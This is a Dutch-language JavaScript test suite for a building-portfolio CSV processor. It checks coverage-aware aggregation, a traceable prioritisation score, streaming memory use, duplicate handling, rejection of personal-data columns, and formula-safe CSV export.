    assert.equal(dak.herkomst, 'DOOR_GEBRUIKER_VERSTREKT');
  });

  test('de drempel ligt op de helft, en precies op de drempel mag het wel', () => {
    assert.equal(DEKKINGSDREMPEL, 0.5);
    assert.equal(aggregeer(panden(10, 5)).totalen.dakoppervlak_m2.toonbaar, true);
    assert.equal(aggregeer(panden(10, 4)).totalen.dakoppervlak_m2.toonbaar, false);
  });

  test('een ontbrekende waarde drukt het gemiddelde niet naar beneden', () => {
    /* Delen door het aantal PANDEN in plaats van door het aantal METINGEN is
       de stille variant van dezelfde fout: 1.000 m² gemiddeld wordt 500. */
    const dak = aggregeer(panden(10, 5)).totalen.dakoppervlak_m2;
    assert.equal(dak.gemiddelde, 1000);
  });

  test('geen enkele waarde: geen nul maar een reden', () => {
    const dak = aggregeer(panden(4, 0)).totalen.dakoppervlak_m2;
    assert.equal(dak.toonbaar, false);
    assert.ok(!('som' in dak));
    assert.match(dak.waarom, /geen van de 4 panden/);
  });

  test('een som van bouwjaren bestaat niet en wordt niet gegeven', () => {
    const jaar = aggregeer(panden(4, 4)).totalen.bouwjaar;
    assert.equal(jaar.toonbaar, true);
    assert.ok(!('som' in jaar), 'bouwjaren werden opgeteld');
    assert.equal(jaar.optelbaar, false);
    assert.equal(jaar.gemiddelde, 1980);
  });

  test('een lege portefeuille is een geldige uitkomst met een reden', () => {
    const uit = aggregeer([]);
    assert.equal(uit.status, PORTEFEUILLESTATUS.LEEG);
    assert.match(uit.waarom, /geen panden/);
    assert.deepEqual(uit.totalen, {});
  });

  test('de verdelingen tellen ook de panden ZONDER waarde', () => {
    const uit = aggregeer(panden(10, 3));
    assert.equal(uit.verdelingen.energielabel.reeksen[0].n, 10);
    assert.equal(uit.verdelingen.energielabel.van, 10);
    const zonder = aggregeer([{ adres: { straat: 'X', huisnummer: 1, plaats: 'Y' }, adressen: [], kenmerken: {} }]);
    assert.equal(zonder.verdelingen.energielabel.zonder_waarde, 1);
  });
});

/* ======================================================================== */
describe('prioriteer · de score is herleidbaar en geen zwarte doos', () => {
  function pand(kenmerken, adressen = 1) {
    return {
      adres: { straat: 'Teststraat', huisnummer: 1, plaats: 'Arnhem' },
      adressen: Array.from({ length: adressen }, (_, i) => ({ straat: 'Teststraat', huisnummer: 1, toevoeging: `B0${i}`, plaats: 'Arnhem' })),
      kenmerken,
    };
  }
  const VOL = { dakoppervlak_m2: 2000, vloeroppervlak_m2: 5000, bouwjaar: 1968, energielabel: 'E' };

  test('de som van de bijdragen IS de score', () => {
    for (const k of [VOL, { ...VOL, energielabel: null }, { dakoppervlak_m2: 100 }, {}]) {
      const s = scoreVan(pand(k));
      assert.equal(s.bijdragen.reduce((n, b) => n + b.punten, 0), s.score);
    }
  });

  test('elke bijdrage draagt zijn ruwe waarde, zijn gewicht en zijn reden', () => {
    const s = scoreVan(pand(VOL));
    assert.deepEqual(s.bijdragen.map((b) => b.naam), Object.keys(GEWICHTEN));
    for (const b of s.bijdragen) {
      assert.equal(typeof b.punten, 'number');
      assert.ok(b.punten <= b.gewicht, `${b.naam} geeft meer punten dan zijn gewicht`);
      assert.ok(b.waarom && b.toelichting, `${b.naam} legt zich niet uit`);
      assert.equal(b.gewicht, GEWICHTEN[b.naam].gewicht);
    }
    assert.equal(s.score_max, 100);
  });

  test('een ontbrekende waarde levert 0 punten en wordt als ongemeten gemarkeerd', () => {
    /* Niet een gemiddelde invullen: dan scoort een pand waarover wij niets
       weten hoger dan een pand met een gemeten klein dak. */
    const s = scoreVan(pand({ energielabel: 'E' }));
    const dak = s.bijdragen.find((b) => b.naam === 'dakoppervlak_m2');
    assert.equal(dak.gemeten, false);
    assert.equal(dak.punten, 0);
    assert.match(dak.toelichting, /geen dakoppervlak opgegeven/);
  });

  test('een pand waarover wij bijna niets weten is NIET rangschikbaar', () => {
    const s = scoreVan(pand({}));
    assert.equal(s.score, 0);
    assert.equal(s.rangschikbaar, false);
    assert.match(s.waarom, /niet laag scorend maar ongemeten/);
    assert.equal(prioriteer([pand({}), pand(VOL)])[1].rang, null);
  });

  test('een groter dak scoort hoger, en het plafond ligt op 4.000 m²', () => {
    const klein = scoreVan(pand({ ...VOL, dakoppervlak_m2: 500 }));
    const groot = scoreVan(pand({ ...VOL, dakoppervlak_m2: 3000 }));
    const enorm = scoreVan(pand({ ...VOL, dakoppervlak_m2: 40000 }));
    assert.ok(groot.score > klein.score);
    assert.equal(enorm.bijdragen.find((b) => b.naam === 'dakoppervlak_m2').punten, GEWICHTEN.dakoppervlak_m2.gewicht);
  });

  test('label G weegt zwaarder dan label A, en de ladder loopt van 0 tot vol', () => {
    const g = scoreVan(pand({ ...VOL, energielabel: 'G' })).bijdragen.find((b) => b.naam === 'energielabel');
    const a = scoreVan(pand({ ...VOL, energielabel: 'A++++' })).bijdragen.find((b) => b.naam === 'energielabel');
    assert.equal(g.punten, GEWICHTEN.energielabel.gewicht);
    assert.equal(a.punten, 0);
  });

  test('meer adressen in één pand levert punten voor een collectieve oplossing', () => {
    const een = scoreVan(pand(VOL, 1)).bijdragen.find((b) => b.naam === 'adressen');
    const acht = scoreVan(pand(VOL, 8)).bijdragen.find((b) => b.naam === 'adressen');
    assert.equal(een.punten, 0);
    assert.ok(acht.punten > 0);
  });

  test('dezelfde portefeuille in een andere regelvolgorde geeft dezelfde rangschikking', () => {
    /* Anders verschuift de aanbeveling aan de klant omdat iemand in Excel heeft
       gesorteerd. */
    const lijst = [
      pand({ dakoppervlak_m2: 1000, vloeroppervlak_m2: 2000, bouwjaar: 1970, energielabel: 'D' }),
      pand({ dakoppervlak_m2: 1000, vloeroppervlak_m2: 2000, bouwjaar: 1970, energielabel: 'D' }),
      pand({ dakoppervlak_m2: 2000, vloeroppervlak_m2: 2000, bouwjaar: 1970, energielabel: 'D' }),
      pand({}),
    ];
    lijst[0].adres = { straat: 'Aalststraat', huisnummer: 1, plaats: 'Arnhem' };
    lijst[1].adres = { straat: 'Zwanenstraat', huisnummer: 1, plaats: 'Arnhem' };
    const voor = prioriteer(lijst).map((p) => p.adres.straat);
    const na = prioriteer([...lijst].reverse()).map((p) => p.adres.straat);
    assert.deepEqual(voor, na);
    assert.deepEqual(voor.slice(0, 2), ['Teststraat', 'Aalststraat']);
  });

  test('prioriteer verandert de ingevoerde panden niet', () => {
    const p = pand(VOL);
    prioriteer([p]);
    assert.equal(p.prioriteit, undefined, 'het invoerobject is gemuteerd');
  });

  test('alleen_rangschikbaar laat de ongemeten panden weg', () => {
    const uit = prioriteer([pand(VOL), pand({})], { alleen_rangschikbaar: true });
    assert.equal(uit.length, 1);
    assert.equal(uit[0].rang, 1);
  });
});

/* ======================================================================== */
describe('10.000 rijen · zonder het geheugen op te blazen', () => {
  function maakBestand(regels) {
    const map = mkdtempSync(join(tmpdir(), 'portefeuille-'));
    const pad = join(map, 'synthetisch-10000.csv');
    /* MACHINEGEGENEREERD en met opzet niet uit het projectregister: deze test
       meet de MECHANIEK en het geheugen, niet de adresherkenning. */
    const kop = '# machinegegenereerd testbestand; geen echte adressen\n'
      + 'Referentie;Straat;Huisnummer;Plaats;Dakoppervlak (m2);Bouwjaar;Label\n';
    const rijen = Array.from({ length: regels }, (_, i) =>
      `P-${i + 1};Proefstraat;${i + 1};Proefstad;${1000 + (i % 500)};${1950 + (i % 70)};${'ABCDEFG'[i % 7]}`);
    writeFileSync(pad, `${kop + rijen.join('\r\n')}\r\n`);
    return { map, pad };
  }

  test('een bestand van 10.000 rijen levert 10.000 panden, gelezen in brokken van schijf', async () => {
    const { map, pad } = maakBestand(10000);
    try {
      const uit = await verwerkPortefeuilleAsync(createReadStream(pad, { encoding: 'utf8', highWaterMark: 16 * 1024 }));
      assert.equal(uit.status, PORTEFEUILLESTATUS.GEREED);
      assert.equal(uit.bestand.telling.data, 10000);
      assert.equal(uit.tellingen.panden, 10000);
      assert.equal(uit.tellingen.samengevoegd, 0);
      assert.equal(uit.totalen.dakoppervlak_m2.van, 10000);
      assert.equal(uit.totalen.dakoppervlak_m2.toonbaar, true);
      assert.equal(uit.panden[0].prioriteit.score, uit.panden[0].prioriteit.bijdragen.reduce((n, b) => n + b.punten, 0));
      /* HET GEHEUGENBEWIJS. De ontleder heeft nooit meer gedragen dan één
         record: zonder dit getal is 'het past in het geheugen' een hoop en
         geen meting. Het bestand zelf is ruim 600 kB. */
      assert.ok(uit.bestand.diagnostiek.grootste_record_tekens < 200,
        `de ontleder droeg ${uit.bestand.diagnostiek.grootste_record_tekens} tekens in één record`);
    } finally {
      rmSync(map, { recursive: true, force: true });
    }
  });

  test('de lezer is lui: drie rijen lezen trekt niet het hele bestand door de ontleder', () => {
    /* Deterministisch bewijs dat er niets wordt gematerialiseerd: wij tellen
       hoeveel brokken de lezer ophaalt. Een lezer die eerst alles inleest,
       haalt ze alle 2.001 op. */
    let opgehaald = 0;
    const brokken = (function* () {
      yield 'Straat;Huisnummer;Plaats\n';
      for (let i = 1; i <= 2000; i += 1) { opgehaald += 1; yield `Proefstraat;${i};Proefstad\n`; }
    }());
    const lezer = leesCsvRijen(brokken);
    const eerste = [];
    for (const r of lezer) { eerste.push(r); if (eerste.length === 3) break; }
    assert.equal(eerste.length, 3);
    assert.ok(opgehaald <= 4, `de lezer haalde ${opgehaald} brokken op voor drie rijen`);
  });
});

/* ======================================================================== */
describe('de synthetische testportefeuilles', () => {
  test('beide bestanden zijn gemarkeerd als synthetisch en verantwoorden hun adressen', () => {
    for (const pad of [COMMERCIEEL, GEMENGD]) {
      const tekst = readFileSync(pad, 'utf8');
      assert.match(tekst, /SYNTHETISCHE TESTPORTEFEUILLE/);
      assert.match(tekst, /GEEN KLANTGEGEVENS/);
      assert.match(tekst, /DE ADRESSEN ZIJN ECHT/);
      /* De pandidentificaties moeten als fictief gemarkeerd zijn: een lezer
         mag ze nooit voor een echte BAG-identificatie aanzien. */
      assert.match(tekst, /PANDIDENTIFICATIES ZIJN FICTIEF/);
    }
  });

  test('commercieel: vier panden uit negen regels, met beide soorten dubbelen gemeld', () => {
    const tekst = readFileSync(COMMERCIEEL, 'utf8');
    const uit = verwerkPortefeuille(tekst);
    assert.equal(uit.status, PORTEFEUILLESTATUS.GEREED);
    assert.equal(uit.bestand.scheidingsteken, ';');
    assert.equal(uit.bestand.telling.data, 9);
    assert.equal(uit.tellingen.panden, 4);
    assert.equal(uit.tellingen.dubbel_op_adres, 2);
    assert.equal(uit.tellingen.dubbel_op_pand, 1);
    assert.equal(uit.tellingen.afgewezen_regels, 2);

    /* Hazenweg 61 en 61-A: één pand, twee adressen, één dak. */
    const hazenweg = uit.panden.find((p) => p.adres.straat === 'Hazenweg');
    assert.equal(hazenweg.adressen.length, 2);
    assert.equal(hazenweg.kenmerken.dakoppervlak_m2, 860);
    assert.equal(hazenweg.kenmerken.vloeroppervlak_m2, 2740);

    /* Utrechtseweg 310-B01 staat er twee keer; het dak telt één keer. */
    const utrecht = uit.panden.find((p) => p.adres.straat === 'Utrechtseweg');
    assert.equal(utrecht.kenmerken.dakoppervlak_m2, 1240);
    assert.equal(utrecht.adres.postcode, '6812AR');
    assert.equal(uit.totalen.dakoppervlak_m2.som, 6230);
    assert.equal(uit.totalen.dakoppervlak_m2.van, 4);
  });

  test('commercieel: de regel zonder huisnummer en de formuleregel worden gemeld met hun eigen regelnummer', () => {
    const tekst = readFileSync(COMMERCIEEL, 'utf8');
    const uit = verwerkPortefeuille(tekst);
    const geenAdres = uit.fouten.filter((f) => f.code === FOUTCODE.GEEN_ADRES).map((f) => f.regel);
    assert.deepEqual(geenAdres, [regelVan(tekst, 'C-008'), regelVan(tekst, 'C-009')]);
    assert.equal(uit.fouten.find((f) => f.code === FOUTCODE.FORMULETEKEN).regel, regelVan(tekst, 'C-009'));
    assert.equal(uit.fouten.find((f) => f.code === FOUTCODE.GETAL_ONLEESBAAR).regel, regelVan(tekst, 'C-003'));
    /* En de verbruikskolom is nergens in de uitvoer terechtgekomen. */
    assert.deepEqual(uit.bestand.geweigerde_kolommen.map((k) => k.ruw), ['Jaarverbruik kWh']);
    assert.ok(!JSON.stringify(uit).includes('268000'));
  });

  test('gemengd: vier regels zonder huisnummer worden geweigerd, elk met zijn regelnummer', () => {
    const tekst = readFileSync(GEMENGD, 'utf8');
    const uit = verwerkPortefeuille(tekst);
    assert.equal(uit.bestand.scheidingsteken, ',');
    assert.equal(uit.bestand.telling.data, 8);
    assert.equal(uit.tellingen.panden, 3);
    assert.deepEqual(
      uit.fouten.filter((f) => f.code === FOUTCODE.GEEN_ADRES).map((f) => f.regel),
      ['G-003', 'G-005', 'G-006', 'G-007'].map((r) => regelVan(tekst, r))
    );
    assert.equal(uit.fouten.find((f) => f.code === FOUTCODE.NUMMERREEKS).regel, regelVan(tekst, 'G-002'));
    assert.deepEqual(uit.bestand.geweigerde_kolommen.map((k) => k.ruw), ['Contactpersoon']);
    assert.ok(!JSON.stringify(uit).includes('de Vries'), 'de contactpersoon staat in de uitvoer');
  });

  test('gemengd: het dakoppervlak is over 1 van de 3 panden bekend en wordt dus NIET als totaal gegeven', () => {
    const uit = verwerkPortefeuille(readFileSync(GEMENGD, 'utf8'));
    const dak = uit.totalen.dakoppervlak_m2;
    assert.equal(dak.toonbaar, false);
    assert.equal(dak.n, 1);
    assert.equal(dak.van, 3);
    assert.ok(!('som' in dak));
    assert.match(dak.waarom, /1 van de 3 panden/);
    /* Het vloeroppervlak is wél volledig en dus wel toonbaar. */
    assert.equal(uit.totalen.vloeroppervlak_m2.toonbaar, true);
    assert.equal(uit.totalen.vloeroppervlak_m2.som, 7200);
  });

  test('gemengd: de rangschikking zet het pand met dak en label F bovenaan', () => {
    const uit = verwerkPortefeuille(readFileSync(GEMENGD, 'utf8'));
    assert.equal(uit.panden[0].adres.straat, 'Bart Crumstraat');
    assert.equal(uit.panden[0].rang, 1);
    for (const p of uit.panden) {
      assert.equal(p.prioriteit.score, p.prioriteit.bijdragen.reduce((n, b) => n + b.punten, 0));
    }
  });

  test('een testportefeuille die door schrijfCsv gaat, blijft leesbaar en veilig', () => {
    const uit = verwerkPortefeuille(readFileSync(COMMERCIEEL, 'utf8'));
    const csv = schrijfCsv(
      ['referentie', 'straat', 'huisnummer', 'postcode', 'plaats', 'dakoppervlak_m2'],
      uit.panden.map((p) => [p.referentie, p.adres.straat, p.adres.huisnummer, p.adres.postcode, p.adres.plaats, p.kenmerken.dakoppervlak_m2])
    );
    const terug = verwerkPortefeuille(csv);
    assert.equal(terug.tellingen.panden, uit.tellingen.panden);
    for (const regel of csv.split('\r\n').slice(1)) {
      for (const veld of regel.split(';')) {
        assert.ok(!/^[=+\-@]/.test(veld), `onveilig veld in de uitvoer: ${veld}`);
      }
    }
  });
});
